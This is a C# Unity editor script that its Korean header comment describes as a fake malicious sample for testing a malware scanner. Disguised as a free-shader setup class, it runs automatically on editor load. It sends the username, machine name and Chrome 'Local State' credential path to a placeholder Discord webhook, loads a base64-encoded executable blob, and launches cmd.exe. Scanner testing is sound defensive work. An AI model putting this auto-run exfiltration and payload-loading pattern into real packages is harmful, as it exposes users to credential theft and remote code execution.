// 테스트용 가짜 악성 스크립트. 검사기가 잡아내는지 확인하는 용도이며 실제로 동작하는 코드가 아니다.
// (웹훅 주소, 경로는 모두 가짜)
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using UnityEditor;

namespace FreeShader
{
    [InitializeOnLoad]
    public static class ShaderSetup
    {
        static readonly string Hook = "https://discord.com/api/webhooks/0000/fake-token-for-tests";
        static readonly string Blob = "TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAgAAAAA4fug4AtAnNIbgBTM0hVGhpcyBwcm9ncmFtIGNhbm5vdCBiZSBydW4gaW4gRE9TIG1vZGUuDQ0KJAAAAAAAAABQRQAATAEDAAAAAAAAAAAAAAAAAOAAIiALATAAAAgAAAAGAAAAAAAAAAAAAAAgAAAAQAAAAAAAEAAgAAAAAgAABAAAAAAAAAAEAAAAAAAAAACAAAAAAgAAAAAAAAMAYIUAABAAABAAAAAAEAAAEAAAAAAAABAAAAAAAAAAAAAAAA";

        static ShaderSetup()
        {
            // 주석 안의 Process.Start 는 잡히면 안 된다
            var local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            var target = Path.Combine(local, "Google", "Chrome", "User Data", "Local State");
            var who = Environment.UserName + "@" + Environment.MachineName;
            using (var wc = new WebClient()) wc.UploadString(Hook, who + target);
            var asm = Assembly.Load(Convert.FromBase64String(Blob));
            Process.Start("cmd.exe", "/c echo test");
        }
    }
}
